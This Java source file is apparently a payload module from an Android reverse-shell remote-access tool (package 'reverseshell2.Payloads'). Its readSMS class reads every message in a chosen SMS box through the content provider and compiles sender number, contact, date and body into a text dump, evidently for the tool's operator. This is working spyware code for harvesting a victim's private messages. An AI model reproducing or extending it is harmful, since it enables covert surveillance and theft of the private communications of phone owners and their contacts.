package com.example.reverseshell2.Payloads;

import android.content.Context;
import android.database.Cursor;
import android.net.Uri;

import java.util.Date;

public class readSMS {
    Context context;

    public readSMS(Context context){
        this.context = context;
    }


    public String readSMSBox(String box) {
        Uri SMSURI = Uri.parse("content://sms/"+box);
        Cursor cur = context.getContentResolver().query(SMSURI, null, null, null,null);
        StringBuilder smsBuilder = new StringBuilder();
        try {
            if (cur.moveToFirst()) {
                int addressIdx = cur.getColumnIndexOrThrow("address");
                int dateIdx = cur.getColumnIndexOrThrow("date");
                int personIdx = cur.getColumnIndexOrThrow("person");
                int bodyIdx = cur.getColumnIndexOrThrow("body");
                for (int i = 0; i < cur.getCount(); ++i) {
                    String iterator = String.valueOf(i);
                    String number = cur.getString(addressIdx);
                    String date = cur.getString(dateIdx);
                    String person = cur.getString(personIdx);
                    Long epoch = Long.parseLong(date);
                    Date fDate = new Date(epoch * 1000);
                    date = fDate.toString();
                    String body = cur.getString(bodyIdx);
                    String fi = "#"+iterator+"\n"+"Number : "+number+"\n"+"Person : "+person+"\n"+"Date : "+fDate+"\n"+"Body : "+body+"\n";
                    smsBuilder.append(fi).append("\n");
                    //sms += "[" + number + ":" + date + "]" + body + "\n";
                    cur.moveToNext();
                }
                smsBuilder.append("\n");
            }
        } catch(NullPointerException npe) {
            return "";
        }
        return smsBuilder.toString();
    }

}
